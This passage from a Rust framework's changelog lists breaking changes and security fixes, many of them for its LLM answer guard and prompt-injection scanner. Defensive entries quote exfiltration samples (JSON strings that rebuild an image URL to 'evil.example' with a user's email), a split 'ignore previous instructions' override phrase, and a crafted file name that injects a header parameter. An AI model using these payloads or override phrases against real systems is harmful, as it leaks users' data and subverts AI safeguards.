    number or name, 600 per array or content operator, 256 per code of a font's `/ToUnicode` ranges
    while the page is read): a page's content must fit in it together with the loaded document, and
    a PDF's parse peaks at about twice the limit. Font parsing is charged at about one byte per
    nanosecond of parser time (1 KiB per CMap value, 64 bytes per hexadecimal digit) on every page
    that loads the font, and the check's walk over what a font or colour space refers to at about
    1 KiB per reference: PDFs whose fonts carry very large CMaps and are used on many pages may need
    a higher limit. PDFs whose font CMaps or Type1 programs nest more than 64 levels are refused.
  - `cargo-phurax new` pins Phurax to the commit the CLI was built from (`rev`), or its release tag
    `v<version>`, instead of the moving default branch.
  - `cargo-phurax api-diff`: `[api_diff.accept]` keys carry a 128-bit digest (32 hex digits) of
    the old and new values (`security:widened:GET /x#3f9c0a17d2b84e6c5a1f0e9d7b2c4a86`), so an
    acceptance no longer covers a further change of the same endpoint; entries without the digest,
    or with the 8-digit digest of earlier builds, accept nothing, and the report prints the key to
    use. A tool that loses `read_only` is a `security:writes` change.
  - `cargo-phurax pki` refuses to write keys into a Docker build context whose `.dockerignore` does
    not exclude them (`--allow-unignored` warns instead); it also reads BuildKit's
    `<Dockerfile>.dockerignore` files, which take precedence over `.dockerignore`: every ignore file
    of the context must exclude the keys, and a Dockerfile (also `Dockerfile.prod`,
    `app.Dockerfile`, `Containerfile`) without its own ignore file needs a `.dockerignore`. Every
    context on the key's path is checked, and Dockerfiles in other directories of the project
    (`docker/Dockerfile`) as if built from the common parent: such repositories need an ignore file
    that excludes `pki/`. `cargo-phurax kube` NetworkPolicies restrict egress to the cloud
    credential endpoints (instance metadata, also IPv6 on AWS, GCP and OCI, GKE metadata server,
    ECS task credentials, EKS Pod Identity Agent): an application that uses Workload Identity or Pod
    Identity needs an explicit allow rule for its endpoint. With `--host`, the Ingress no longer
    publishes `/q` (it goes to a Service without endpoints, `<name>-closed`): probes and in-cluster
    scrapers reach the pod directly; add an Exact path for `/q/health/ready` if an external monitor
    needs it.
    `cargo-phurax audit` needs the `cargo-deny`/`cargo-audit` binaries on an absolute `PATH` entry
    or in `$CARGO_HOME/bin`.
  - Dev Services: PostgreSQL, MySQL (root now `MYSQL_RANDOM_ROOT_PASSWORD`), SQL Server, Oracle and
    the Keycloak administrator get a random password per container instead of `phurax`/`admin`.
    Existing containers are recreated once (dev data lost once); `docker inspect
    phurax-<project>-<service>` shows the password.
  - The Dev UI refuses HTTP/1.0 requests (nginx's default towards upstreams) and every request from
    a peer in `http.rate_limit.trusted_proxies`.
  - The per-endpoint (`#[rate_limit]`) and per-principal memory store holds at most
    `http.rate_limit.max_entries` (100000) counters; when it is full, new clients of a network (or
    principal, tenant) that already holds many counters share one budget until the window ends.
  - MCP: under a flood of anonymous callers, callers of one `/24` (IPv6 `/48`) share a rate window,
    and past 100,000 anonymous windows new anonymous callers of a `/16` (IPv6 `/32`) holding more
    than the average are refused.
  - The prompt-injection scanner (`phurax::ai::guard::scan`, MCP, agents, A2A, knowledge) matches
    override phrases across line breaks and blank lines and reads about 680 more characters as
    Latin letters; knowledge documents whose phrase spans two passages or the title and the text are
    refused under `injection = "reject"`.
  - LLM answers: a placeholder glued to letters, digits, `@`, `-`, `_` or `.` plus a letter after
    it, or to an ASCII letter, digit or one of `.+-_@` before it (`[EMAIL_1]s`, `x[EMAIL_1]`), keeps
    the placeholder; streams hold a placeholder back until the next characters decide (at most 256
    bytes). Inline images CommonMark reads as references (`![x](/a.png "t" extra)`, across lines, in
    a table cell) and, in answers with an image, reference definitions to other hosts are withheld;
    tags spanning a line that starts with `>` are withheld.
  - `cargo-phurax third-parties`: a `messaging.url` in which several servers carry credentials lists
    only the last of them; put credentials into `[messaging.nats]`/`[messaging.kafka]` to list every
    server.
  - `messaging.trust_incoming_context` accepts `"always"` and `"never"`; other words, also
    `"trusted_proxies"`, stop the start.
  - Call the CLI as `cargo-phurax <command>`: the README, `llms.txt`, the agent skill, the
    `AGENTS.md` and ignore files `cargo-phurax new` writes, and the messages of Phurax and
    cargo-phurax now all say `cargo-phurax …`. Typed inside a checkout, `cargo phurax` runs an
    `[alias] phurax` from the checkout's `.cargo/config.toml` instead. cargo-phurax warns when such
    an alias shadows `cargo phurax`, refuses to run when cargo started it while one is visible, and
    prints a shell function that sends a typed `cargo phurax` to the binary.
  - `cargo-phurax sbom` and `cargo-phurax audit` no longer read the project's `.cargo/config.toml`
    and `rust-toolchain.toml`. A project that defines a registry, source replacement or `[patch]`
    there passes `--checkout-config`. `cargo-phurax audit` with cargo-audit needs a `Cargo.lock`.
- `app_namespace` moved to `phurax_core::namespace` (`phurax::namespace` re-exports it).
- `SqlSyntax` has two new fields, `dollar_quotes` and `q_quotes`.
- `#[derive(Classified)]` reads `#[serde(rename(serialize = "…"))]` and `rename_all(serialize = …)`;
  a rename form it cannot parse is a compile error instead of being ignored.
- `cargo-phurax threat-model` lists public gRPC methods and public MCP tools that are not read-only
  as unauthenticated state changes. The skill's REST recipe gives out ids from a counter and checks
  the order policy on `PATCH` too.
- In prod, Oracle `oracle://` URLs log a warning at startup (Cassandra without `db.tls = true`
  now stops the start, see Security).
- `OidcConfig` has a new field `id_token_clients`; code that builds it with a struct literal needs
  `id_token_clients: None`.
- `Webhooks::verify` is deprecated: it remembers webhook ids in this instance only, even with Redis
  configured, and logs a warning when a shared replay store is configured. Use `Webhooks::handle`.
- `mask_url_password` hides everything before a userinfo `@` except a plain user name (a token
  userinfo such as `https://TOKEN@host` included), so `http://h/p@x` is shown as `http://***@x`.
- `cargo-phurax` runs as `cargo-phurax <command>` as well as `cargo phurax <command>`.

### Security

- LLM answer guard: a Markdown image nested in another image's alt text could be read by the guard
  and by CommonMark renderers as different images, so an image to another host could pass. Images
  whose alt text holds unescaped brackets, a backtick, `<`, `$` or escaped brackets/parentheses
  are now withheld whatever their target; the fuzz oracle also parses with math extensions.
- mTLS: `client_crl_files` were applied to the client certificate only; a revoked intermediate CA
  still admitted its certificates. The whole chain is now checked, and an expired list of an upper
  CA refuses the certificates under it.
- OIDC cookie sessions had no `revalidate_at`, so their streams and sockets outlived a logout
  until the access token expired. They are now re-checked within 5 minutes.
- DPoP: seen proofs were kept per process, so a captured proof could be replayed once against each
  further instance. They are now shared through the Redis session store when one is configured.
- Erasure accepted wrapped subject keys under any authenticating hybrid key, including one whose
  signing key only seal-only services hold, so such a service could plant a subject key and read
  data sealed for it. Only the primary, AES keys and hybrid keys whose signing key this instance
  holds are accepted.
- Audit events of tasks a request spawned (MCP and LLM streams, AG-UI, batches, WebSocket and
  WebTransport handlers) lost the request's client address and id. They now keep the scope.
- Conflicting forwarding headers behind a trusted proxy fell back to the proxy's address without a
  trace and shared its rate-limit, WebSocket and MCP buckets. Audit and refusal events now record
  the conflict and both addresses, and such requests get their own bucket in the global rate
  limit, the WebSocket connection cap and the anonymous MCP key.
- Text formats of the log: subjects, tenants, document ids, upstream and model error text and
  other untrusted values could carry line breaks or invisible characters and forge or hide log
  lines. They are escaped everywhere through `phurax::core::log`.
- REST clients with `proxy = true` exempted the egress proxy's host from the address check on
  every port, so with `no_proxy` covering it other services on that host were reachable. Only the
  proxy port is exempt now.
- Oracle: the tenant-scoped `count` trusted the database's comparison, which can be lossy under a
  non-Unicode charset; it now counts only rows whose stored tenant matches exactly.
- `cargo-phurax audit` with `[bans.build]`: a FIFO, device or a link out of the checkout in a
  build-script crate could make cargo-deny hang or read outside the checkout. Such checkouts are
  refused.
- `cargo-phurax pki issue` treated a git ignore rule as proof that a CA key was the user's own, so
  a key shipped in a source archive with a planted repository signed without a warning.
- Knowledge ingestion charged a simple font's `/Differences` array per element only, and a glyph name object
  shared by many elements once. pdf-extract converts the name it points to on every element, and scans the
  `/BaseFont` and normalises the `/ToUnicode` entry each time, so a PDF within `max_pdf_work_bytes` could keep a
  parser thread busy for hours and hold its PDF slot past the timeout; two tenants could block PDF ingestion for
  everyone. Every element is now charged the bytes it makes pdf-extract handle. CFF glyph names are charged per
  code. Text operators and font encodings of a kind pdf-extract panics on (where the panic message would format
  a large value outside the memory budget) are refused before parsing.
- PII redaction (`[llm.pii]`, on by default) took time quadratic in the number of distinct values in a request:
  one message with tens of thousands of distinct e-mail or IP addresses could block a worker for minutes before
  any budget was charged. Known values are now replaced in one pass and placeholders looked up by hash; 90,000
  distinct addresses take well under a second. When two known values overlap, the longest one starting first
  is replaced.
- `Redaction::restore_json` (used by `extract`) ignored object keys, so a placeholder in a value whose key ended
  in a URL or an open tag was restored. Keys now count as the text before their value.
- With `fallback`, attempts that failed (timeout, 429/5xx) before another model answered were not charged to the
  tenant budget. Each now counts its reservation, as a call that fails altogether does.
- The Postgres knowledge store let every passage guarded by a permission into the search's `LIMIT` and dropped
  the unreadable ones afterwards, so passages behind permissions the caller lacks could push readable ones out of
  the results. Permissions, wildcard grants included, are now decided in the query, as tenant, public and roles
  already were.
- Text uploads (text/plain, text/csv, text/markdown, application/json) with control characters other than tab,
  LF and CR are refused with 415. ESC let a browser read such a file as ISO-2022-JP, where an escape sequence
  inside a tag name hid a `<script>` tag from the markup scan.
- `#[cached]` and `#[circuit_breaker]` methods in a generic `impl<T>` shared one cache or breaker (and one cache
  name and Redis key prefix) across all `T`. Each `Self` type now has its own.
- Oracle: `phurax_subject_keys` compared subject ids in the database character set, so on a non-Unicode
  database (WE8MSWIN1252, WE8ISO8859P1) erasing one subject could delete the key of another whose id converts
  to the same text. Subject keys are now read, inserted and deleted only for the exact id, compared in Rust; an
  id the character set cannot hold is refused.
- Audit trail: refusals from many networks could use up the places kept for first refusals while the writer was
  behind. An eighth of them is now kept for refusals that name a caller, one per caller and action per minute.
- `cargo-phurax pki` started `git` through relative PATH entries with the work tree as working directory, so a
  `git` in the checkout ran when PATH contained `.` or an empty entry. git is now taken from absolute PATH
  directories only.
- `cargo-phurax pki issue` and `pki ca` asked git about the key's exact path, so on a case-insensitive file
  system a committed `pki/CA.KEY` with `/pki/` in `.gitignore` was used. A key git tracks in any letter case is
  now refused.
- `cargo-phurax audit` checked the files cargo-deny reads only for the project's own crates. For git
  dependencies, a `license-file`, `LICENSE*`/`COPYING*` link or clarify/bypass path leading out of the
  dependency's git checkout (an outside file hashed, `/dev/zero`) is now refused or the entry dropped. Registry
  crates are not checked.
- `#[rate_limit]` on an endpoint that is not `#[permit_all]` let one account lock out every other account at its
  client address. Its requests kept counting against the budget the address's accounts share after its own limit had
  refused them. Requests the account's own limit refuses, and requests the access rule refuses with 403, now count
  only against that account. On public endpoints a principal over its limit no longer spends another address's
  budget. Applies to REST and gRPC.
- Answers of the identity provider (OIDC discovery document, JWKS, token endpoint) were read into memory without a
  size limit. Discovery documents and key sets over 1 MiB and token responses over 256 KiB are now refused before
  they are buffered. Token verification or the login then fails as when the identity provider is unreachable.
- Knowledge ingestion charged a PDF page's content to `max_pdf_work_bytes` only by its decoded bytes,
  although pdf-extract parses it again on every page into objects many times that size. A small content
  stream shared by many pages, or one page listed again and again in `/Kids`, could make the parser do
  hundreds of times the budget's work and hold the tenant's PDF slot past the timeout. Each page is now
  charged what parsing its content builds, as Form XObjects already were at every draw, and such files are
  refused before parsing.
- HTTP/2 connections now carry at most 100 requests at once, the same as HTTP/3. Before, hyper's default of 200
  streams per connection applied, so `http.max_connections_per_client` did not bound how many requests one address
  could have open (about 51,200 instead of 256). The server also limits streams that are reset before they are
  accepted, and it sends keep-alive pings every `http.header_read_timeout_secs`, closing connections whose peer
  does not answer.
- An open mTLS connection now ends when an intermediate CA certificate in the client's chain expires. Before, only
  the leaf's expiry was checked between reloads of `client_ca_file` / `client_crl_files`, so requests kept being
  served after an intermediate had expired. Now the chain is verified again when one of its certificates expires,
  over TCP and over HTTP/3.
- Over HTTP/3 the client address is now always the QUIC peer. Phurax terminates QUIC itself, so a hop in front of
  the UDP port cannot be an HTTP proxy. Before, a client could choose its rate-limit and audit address with
  `X-Forwarded-For` or `Forwarded` if that hop was listed in `http.rate_limit.trusted_proxies`.
- MCP client: a remote server's `tools/list` pages were all kept as parsed JSON values before
  the allow-list was applied, so ten 10 MiB pages could take more than a gigabyte of memory. Each
  page is now read on its own and only the first definition of each allowed tool is parsed and
  kept (at most 1 MiB each). Reading stops once every allowed tool is found.
- MCP and A2A clients: a whole answer (every SSE event, the agent card, `message/send` answers)
  was parsed into JSON values and the result was cloned, which made a 10 MiB body take about
  340 MB. Only the reply to the request is read now, other events and unused fields are skipped
  without being parsed, and the result is no longer cloned. A tool's `structuredContent` over
  1 MiB gives way to the result's text.
- Agent approvals: a paused run was not checked against its own `expires_at` when it was shown or
  decided, and someone who could write to the approval Redis (without `app.store_secret`) could
  write a decided run's sealed copy back so that it waited again. Expired runs and runs filed under
  another id are now refused. Taking a run leaves a marker in Redis for the rest of its lifetime,
  and the instance remembers the ids it took, so a copy written back is not handed out again.
- LLM providers: error types from a provider (error answers, failed batch requests, stream error
  events) were logged as they came, so line breaks could forge lines in a text-format log. They
  are now cut to 64 characters with control characters replaced, like tool names.
- MCP and A2A clients and the A2A/AG-UI run limit told callers apart by tenant and subject only,
  so the same subject from two identity sources (a second issuer with `shared_subjects`, an API
  key or client certificate with the same subject) shared an MCP session, tool list, agent card
  and run-limit window. The identity source is now part of the key, as for approval replies.
- `cargo-phurax audit` let cargo-deny read files that a checkout's crates named outside the checkout:
  a `license-file` or build script with an absolute path or `..`, or a committed `LICENSE*`/`COPYING*`
  link. cargo-deny then printed a hash of a file anywhere on the machine, or read `/dev/zero` until
  memory ran out. `audit` now refuses such a project before cargo-deny starts, also with
  `--checkout-config`.
- `cargo-phurax audit` without `--checkout-config` passed `[[licenses.clarify]]` `license-files` and
  `[[bans.build.bypass]]` `allow` paths from the checkout's deny.toml to cargo-deny when they were
  committed links out of the checkout. cargo-deny then hashed the target and printed the hash. Those
  entries are now left out with a note, as clarify entries with absolute or `..` paths already were.
- `cargo-phurax audit` without `--checkout-config` accepted a `[graph] targets` entry from the
  checkout's deny.toml that was a path to a `.json` target specification. cargo-deny passed it to
  `cargo fetch --target`, and older cargo versions then read the file outside the checkout and quoted
  it. Only target triples (letters, digits, `_`, `.`, `-`, not ending in `.json`) are accepted now.
- `cargo-phurax pki issue` signed certificates with a `ca.key` that git tracks or does not ignore and
  only printed a warning. A CA key that came with a checkout is held by every reader of the
  repository. `pki issue` now refuses unless `--allow-unignored` is given, as `pki ca` already did.
- SQLite: the outbox no longer holds the database write lock while it sends, and an idempotent
  handler no longer runs inside an open write transaction; other writers were blocked for the
  whole send or handler (`database is locked`) and the handler could not write itself.
- Metrics: the Prometheus recorder of the default path (no OTLP) is drained every 5 s; without a
  scrape its histograms grew without bound.
- Audit trail: `verify_chain` pins the key of the start record; a chain continued with another
  trusted key no longer verifies.
- `cargo-phurax audit`: `licenses.clarify` entries of the audited crate are kept only for plain
  relative paths inside the checkout; other paths are dropped with a note.
- `cargo-phurax audit`: output of cargo-deny and cargo-audit and the third-parties, AI-BOM, CBOM
  and quantum summaries are escaped for the terminal.
- SECURITY.md, README: the cosign and `gh attestation verify` commands pin the release workflow
  on `refs/heads/main` instead of accepting any ref.
- HTTP: the refusal table of the rate limiter and the MCP elicitation wait table no longer scan
  all entries under their lock when full.
- Client IP: disagreeing `X-Forwarded-For` and `Forwarded` headers can be settled by
  `http.rate_limit.forwarded_header` instead of falling back to the proxy address.
- LLM agents: an approval of a caller without a tenant is no longer readable or decidable by an
  approver of the tenant its budget is booked to (`Chat::tenant`).
- LLM agents: a paused run gets the `[auth.permissions]` mapping in force when it is read, decided
  and continued; a permission removed after the pause is no longer used. Runs paused by an
  earlier version keep only stored permissions the current mapping still grants.
- LLM: streamed answers withhold values of own `[llm.pii] patterns` that span whitespace, as
  `chat()` does.
- LLM: an already redacted value no longer splits a later card number or IBAN, so its remaining
  digits no longer reach the provider.
- REST client: the `base_url` of a named client is trusted by origin (scheme, host and port), no
  longer by host name. With `allowed_hosts` covering the base host, absolute URLs and redirects to
  another port or scheme of that host skipped the address check (e.g.
  `https://payments.internal:9000/` next to a base URL on `:8443`); they are now checked like any
  other host, and a redirect from the base origin to another port or scheme of its host is refused
  (`400`) – request that URL directly or point `base_url` at it.
- `#[derive(Entity)]`: `#[tenant(...)]` or `#[tenant = ...]` (and the same forms of `#[id]`) were
  ignored, which made a tenant-scoped entity `Unscoped`, without a tenant filter. They are now a
  compile error, and so are `#[id]`/`#[tenant]` on the struct and `#[entity(...)]` on a field.
- Logging: `RUST_LOG` no longer silences the audit trail and security events. It replaced the whole
  filter, including `phurax::audit=info` and `phurax::security_events=info`, also for the OTLP log
  export; both stay at `info` on top of `RUST_LOG` now, unless `RUST_LOG` names such a target
  itself.
- OIDC: a string in `roles_claim` is one role. It was split on spaces, so a role or group named
  `Billing admin` granted `admin`. Only scope claims (`scope`, `scp`) are read as space-separated
  lists; a string in any other `permissions_claim` is one permission, and `role_mapping` keys match
  the whole value.
- HTTP/3: QUIC `DATAGRAM` frames are refused unless WebTransport is on; before, quinn's default
  buffered up to 1.25 MB of them per connection that nothing read, on top of the documented 2 MiB
  receive window. With WebTransport, unread datagrams are kept up to 64 KiB per connection (oldest
  dropped first), and outgoing ones up to 64 KiB. Response data a client has not acknowledged is
  bounded to 2 MiB per connection (quinn's default: 10 MB); one connection moves at most 2 MiB per
  round trip.
- Client address behind `http.rate_limit.trusted_proxies`: RFC 7239 `Forwarded: for=` is read like
  `X-Forwarded-For` (right to left, while the hops are trusted proxies). Before, only
  `X-Forwarded-For` was read, so behind a proxy that writes only `Forwarded` and passes the
  client's `X-Forwarded-For` on, the client chose its own address for the per-IP rate limit,
  WebSocket connection shares, idempotency and endpoint rate-limit scopes and audit logs. If both
  headers name a client and disagree (a proxy wrote one and passed the client's other one on),
  the address is the proxy's.
- WebSocket tickets (memory store): `max_tickets` accounts holding one unused ticket each no
  longer lock out everyone else. An account without an unused ticket now always gets one; when
  the store is full and every account holds about the same, the ticket that expires first ends
  (and the per-account counts give up the one that expires first among those holding the
  fewest). An account that already holds one still gets `503` in that case.
- Redis: `#[cached(store = "redis")]` values and the records of the Redis idempotency store
  (`http.idempotency.store = "redis"`) are sealed like sessions: bound to `app.namespace` and the
  key, and with `app.store_secret` an HMAC-SHA256. A value a Redis writer without the secret
  planted under the (publicly computable) key, one moved from another key and one from before this
  release is no longer served or replayed: a cache entry counts as a miss, an idempotency record as
  a free key (the request runs). In prod the Redis idempotency store needs `app.store_secret`
  (start error; `app.allow_store_without_secret = true` opts out). Redis caches without it stay off
  (every call computes, an error naming the setting is logged). Setting or changing the secret
  empties the caches and frees the kept Idempotency-Keys.
- MCP: a streamed tool call (SSE, with a `progressToken` or a tool that asks the client) stops when
  the client disconnects, and runs at most `http.request_timeout_secs` like a plain call. Time
  spent waiting for the client's answers to elicitation or sampling requests does not count.
  Before, the call ran on in the background after the response stream started, past the request
  timeout and the load shedder. A call that runs out of time ends its stream with the JSON-RPC
  error "the tool call took too long".
- Agents: `#[tool(outbound)]` declares a local tool that sends its arguments out of the
  application (email, chat, webhook). Its arguments are treated like those of a remote MCP tool:
  personal data stays a placeholder (`[EMAIL_1]`), and they pass `[llm] answer_guard` (secrets and
  personal data the model added are withheld, or with `block` the call is refused). Before, every
  local tool got the caller's personal data back, so an injected prompt could make a mailing tool
  send it out. Other local tools are unchanged. `ToolRegistration` gains the field `outbound`.
- LLM: `Redaction::restore_json` now follows markup across strings: a placeholder in a string that
  continues an HTML tag, a Markdown or `<…>` link destination or a `<style>`/`<script>` element
  left open by the strings before it stays a placeholder, as it does when the same text is one
  string. Before, a space between the strings let the value be put back into an image URL
  (`["<img src=\"https://evil.example/? ", "[EMAIL_1]\">"]`). Markup left open for more than
  16 KiB keeps every placeholder after it.
- LLM: the answer guard now withholds OpenPGP private keys (`-----BEGIN PGP PRIVATE KEY
  BLOCK-----`), also in streams, as it does PEM private keys.
- LLM: the image guard reads a `data:` URL as a browser does, without tabs: `data:image/\tsvg+xml`
  (or `&Tab;`) is withheld like any SVG data URL.
- Knowledge: the PDF checks now read font names the way pdf-extract does. pdf-extract decodes a
  name that starts with a UTF-16 byte order mark (`/#FE#FF#00T#00y#00p#00e#000` is `Type0`), the
  checks compared the raw bytes, so a Type0 font or a `/FontFile3` CFF program named so was built
  by the parser but never charged: a 25 KB PDF took about 300 MB while reading and a 7 KB one kept
  the parser busy for seconds within the work budget. `/Subtype`, a CFF program's `/Subtype` and
  the `/BaseFont` of a core font are now compared decoded; such files are refused (or read) like
  their plainly named equivalents.
- Knowledge: the PDF checks now find a stream's cost where lopdf reads it. A page's `/Contents`
  array, a colour profile, a font program or a function may name an object that is only a reference
  to the stream (`6 0 R`, object 6 being `7 0 R`); the checks looked the cost up under the first id
  and charged nothing for a page listing (lopdf inflated it at every listing: seconds of CPU from a
  2 KB file) and only the compressed bytes for a profile (about 33 MB of memory per `q` charged at
  32 KB). Every lookup now follows the chain, a stream used twice by one colour space (ICC alternate
  and tint function) is charged twice, and each page's `/MediaBox` (inherited) and `/ArtBox`, which
  pdf-extract converts on every page, are charged per page.
- Knowledge: the PDF load preflight now treats objects of the same number as lopdf does: lopdf keeps
  the last one (an object stream it cannot read replaces nothing) and copies that object's data once
  for every entry of that number that had none; the preflight charged each entry by its own
  `/Length`, so 64 entries were charged one copy and lopdf made 64.
- `cargo-phurax pki`: the `.dockerignore` check no longer trusts lines that Docker (which reads a
  pattern as a Go regexp) matches differently from a glob: a class that can match `/` (`[^x]`), a
  backslash before a letter or digit (`\a`, `\d`), a trailing backslash, `^` outside a class, or
  `*` and `?` inside a class. Such a line never counts as excluding a key and always as including
  it again, so `/pki/` with `!pki[^x]ca.key`, or `pki/c\a.key`, is refused instead of reported as
  safe.
- `cargo-phurax pki issue` warns about a CA key of unknown origin outside a git work tree as well:
  one inside a Cargo project (it may have come with a downloaded source archive) and, anywhere, one
  that other users can read (`pki ca` writes it with mode 600).
- `cargo-phurax api-diff` writes the baseline's `profile` with control characters as visible
  escapes, and `--format json` writes DEL, C1 controls, line separators and bidi marks as `\u`
  escapes; the terminal summaries of `threat-model` and `data-map` escape what the application
  reports.
- Passkeys: a running passkey session now ends once the identity-provider login behind it is older
  than `auth.passkeys.snapshot_max_age_secs`, like an expired session; before, the age was checked
  only at the passkey login, so with `auth.session.max_age_secs` above it a session kept the old
  roles and tenant past that age. Principals of passkey sessions are re-checked by then
  (`revalidate_at`).
- Uploads: a text file must be UTF-8 without NUL bytes to its end, not only in its first 512 bytes.
  A text head followed by binary data (e.g. a ZIP that `allowed_types` excludes) was stored as
  `text/plain` or `text/csv`, and is now refused with `415` while it is read. Characters split
  across chunks are still read as one. The same holds for allowed HTML, SVG and XML.
- Uploads: `safe_file_name()` replaces `"`, `\`, `;`, `,`, `=`, `*` and `%` with `_` (and drops
  control characters, also for a hand-built `Saved`). A crafted name such as `x";
  filename*=UTF-8''p.html; a=".gif` could add a parameter to `Content-Disposition` and turn a GIF
  download into `.html`; it no longer can.
- Uploads: an office type was taken from the client's claim on the ZIP signature alone, so an
  allow-list of `docx` accepted any ZIP. An OpenDocument file must now name its type in its first
  entry (`mimetype`), and an Office Open XML file must hold `[Content_Types].xml` and a part in
  `word/`, `xl/` or `ppt/`. Any other ZIP declared as such a type is refused with `415`.
- Databases: tenant-scoped `persist` on SQL Server, Oracle and MySQL/MariaDB (and SQLite/Postgres)
  reads the stored row back and checks its tenant exactly inside the insert's transaction. A row
  whose tenant column stored a different value (a `VARCHAR`/non-Unicode column that best-fits
  `acāme` to `acame`, a `CHAR(n)` or too short column, MySQL without strict `sql_mode`, a trigger)
  is rolled back and the call fails with `500`; before, the row stayed in the other tenant.
- Oracle: tenant-scoped `update` rolls back a row whose tenant does not match exactly (the check ran
  after the commit), and tenant-scoped `delete_by_id` locks and checks the matched rows in Rust
  before deleting. SQL Server and MySQL/MariaDB scoped `update`/`delete_by_id` do the same.
- Oracle: a session whose `Db::with_connection` closure (or a repository call) panicked went back to
  the pool with the session state it set; it is now dropped from the pool.
- Rate limits: the holder of a signed link was counted against `http.rate_limit.per_principal` as
  the subject the link was made for, so anyone holding a link made for alice could push alice's own
  requests on the whole API into `429`. The holder is now counted in the link's own namespace
  (signing key, subject and client network). Only the grant the access guard verified selects that
  namespace; a token's own `"auth": "signed_url"` claim does not.
- Rate limits: on a `#[permit_all]` `#[rate_limit]` endpoint (a login, an OTP check), one address
  got the limit once anonymously plus once per own account's token (up to 11 times the limit). A
  request that carries a principal now also spends its client address's budget.
- AI guard: the prompt-injection guard (`guard::scan_json`, `guard::sanitize_json`, and so the agent
  and MCP output guards and the MCP tool-schema check) missed an override phrase or role marker
  split across adjacent JSON strings, array items or a key and its value (`["ignore previous",
  "instructions"]`). It now also finds them as the model reads them in the serialized value. Text is
  not rewritten; with `output_guard = "block"` such a result is withheld.
- Knowledge: a soft mask set by an ExtGState was undercounted, so a small PDF could make the parser
  hold about 15 times `knowledge.max_pdf_work_bytes`. It is now charged at the size of the copy the
  parser makes of it at every `q` (a whole parsed object for each value), and the copies saved by
  `q` count as memory held while the content stream is read.
- CLI: `sbom` and `audit` checked a different set of manifests than cargo reads, so a checkout could
  get a linked `Cargo.toml` past the symbolic-link and inside-the-checkout check. Cargo then parsed
  any file on the machine as a manifest and showed part of it in its error. Five cases are fixed:
  - Workspace members given as absolute paths (the leading `/` was dropped).
  - Explicit members that are also listed in `exclude`, or that lie below an exclude entry written
    with `..`.
  - A package excluded by the nearest workspace, for which cargo takes the next workspace further
    up.
  - An ancestor package that names its root with `package.workspace`.
  - The manifests above a path dependency that lies outside the workspace, which cargo reads to find
    that dependency's own workspace.

  Members are now joined to the root as cargo joins them, and the root is found as cargo finds it.
  A `package.workspace` that names an ancestor above the git work tree no longer widens the checkout
  to that ancestor unless that ancestor is a real `[workspace]`.
  A member pattern whose fixed part lies outside the checkout (e.g. `/*`) is refused before any
  directory is listed, and a symbolic-linked directory named in `exclude` is no longer an error,
  as cargo does not read through it.
- LLM: the answer guard judged the strings of a JSON answer (`extract`) and of remote tool-call
  arguments one by one, so strings that only form an image once the application joins them
  (`"Hello!"`, `"[r]"`, `"[r]: https://…"`) went through, and a reference definition was judged only
  in a string that itself held `![`. The strings are now also read joined in the order they are
  written; with a `!` or image in any string, reference definitions to other hosts in every string
  are withheld, and with such a definition anywhere, every image is.
- LLM: a value ending in `!` put back before `[x](https://…)` made the link an image the answer
  guard never saw. `!` now counts as markup for `[llm.pii] patterns`: an own pattern that can match
  it (e.g. `CODE-[A-Z0-9!]+`) is a startup error, and a value with `!` is never put back.
- LLM: `restore_json` (structured answers, tool input) put a value back into a string that continues
  a URL begun in the string before it (`["https://evil.example/?d=", "[EMAIL_1]"]`); it now stays a
  placeholder there, as in one string.
- LLM: targets were read without HTML's legacy character references that have no `;`, so `&amp#58;`
  was not read as `&#58;`, as a browser decodes attribute values and a frontend that decodes twice
  reads them. Targets are now also read with these references.
- Idempotency: client errors (`4xx`) answered to anonymous callers were kept for `ttl_secs`, so
  anonymous clients from a few dozen networks could fill the anonymous half of the store for 24
  hours with answers any request gets, and lock other anonymous clients out of new keys. They are
  now kept for 5 minutes at most (`ANONYMOUS_CLIENT_ERROR_TTL`, or `ttl_secs` when shorter). A retry
  within the 5 minutes is still replayed; a later one runs again. Successful answers and answers to
  principals keep `ttl_secs`.
- Security events (`sink = "http"`): while the collector was down, a flood of one refusal each from
  thousands of IPv6 `/64`s (one `/48`) cut every earlier client's queued events down to its newest
  one. The queue's fair share now counts per network (an IPv6 `/48`, an IPv4 `/24`; users and
  actions on their own), so such a flood pushes out only its own events, and a flood from many
  networks leaves every earlier network at least 8 of its queued events.
- LLM: a streamed answer could go out cut inside a complete image or tag; when the next piece held a
  leak whose withholding took a `](` or `>` away, the joined text became an image to a host the
  whole answer never named (the whole-answer check withheld it). A stream now waits with an image
  or tag until it can send it whole.
- LLM: a card number or IBAN directly followed or preceded by more digits or words
  (`4111 1111 1111 1111 12/27`) was sent to the provider in clear, because the longer match failed
  its Luhn or IBAN check and no shorter one was tried. The parts of such a match that begin and end
  at a word's edge are now tried too.
- CLI: the check for an `[alias] phurax` that shadows `cargo phurax`, run at every start, kept
  every parsed cargo configuration of an `include` chain (64 files of 4 MiB: tens of GB) and left
  files over 4 MiB out although cargo reads them. It now parses at most 128 KiB a file and 512 KiB
  a chain, one file at a time, and names a file it does not parse as one that may define the alias.
- Observability: with OTLP export on and the collector slow or down, the log and span export queues
  (2048 entries each) kept request-derived strings uncut, such as request paths of up to 64 KiB.
  Strings of queued log records and spans are now cut to 2048 bytes, as in the audit trail.
- Cassandra: conditional writes ran at the driver's default `LOCAL_SERIAL`, so with a keyspace
  replicated to several datacenters two of them could both apply `IF NOT EXISTS` for the same key
  (two subject keys, a cluster lock held twice, an entity overwritten), and a revoked API key or a
  deleted subject key could still be read in another datacenter. Conditional writes now run at
  `SERIAL` (new key `db.serial_consistency`, `"serial"` or `"local_serial"`), and revocations and
  subject-key deletions are acknowledged by a quorum in every datacenter.
- Rate limits: `#[rate_limit]` counted only per principal when a credential came along, so each
  further own account (or API key) from one client added the whole limit of an endpoint. All
  principals of one client address (network) now share ten times the limit as well.
- CLI: `audit` without `--checkout-config` copied the `[graph] targets` of the checkout's
  `deny.toml` into cargo-deny's configuration as they were; cargo-deny passes each one on to
  `cargo fetch --target`, so a target starting with `-` became an option of cargo. Empty targets
  and targets starting with `-` are now refused, as ignored advisory ids already were.
- Knowledge: a Type3 font skipped the refusal of more than 256 `/Widths`, and its width map
  (built again for every name a page selects the font by) was counted at about 8 bytes an entry
  against some 37 it takes, so a parse could peak at 4.7 times `max_pdf_work_bytes`. Type3 fonts
  with more than 256 `/Widths` are now refused like other simple fonts, and every simple font's
  width map is held at 40 bytes an entry for each name a page selects it by.
- Knowledge: pdf-extract fills a CIDFont's width map with every element of the array after each
